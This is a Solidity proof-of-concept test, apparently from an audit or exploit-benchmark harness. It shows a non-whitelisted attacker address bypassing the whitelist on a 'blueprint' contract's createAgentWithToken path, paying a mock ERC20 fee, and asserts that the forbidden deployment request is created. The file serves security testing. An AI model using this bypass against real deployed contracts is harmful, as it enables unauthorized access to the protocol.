// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_485_L11_r1 is ExhibitHarness {
    address internal attacker = address(0xB0B);
    address internal feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);

        // Setup ERC20 payment path as admin
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Fund attacker and approve protocol
        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), 1000e18);

        // Attacker is not whitelisted
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker is whitelisted");

        bytes32 pid = keccak256("proj_token_bypass");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid,
            "proposal",
            address(0),
            "server",
            address(mockToken)
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: non-whitelisted attacker created an agent request
        bytes32 reqId = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(reqId != bytes32(0), "no request created");
        assertEq(mockToken.balanceOf(feeWallet), 100e18, "fee not paid");
    }
}
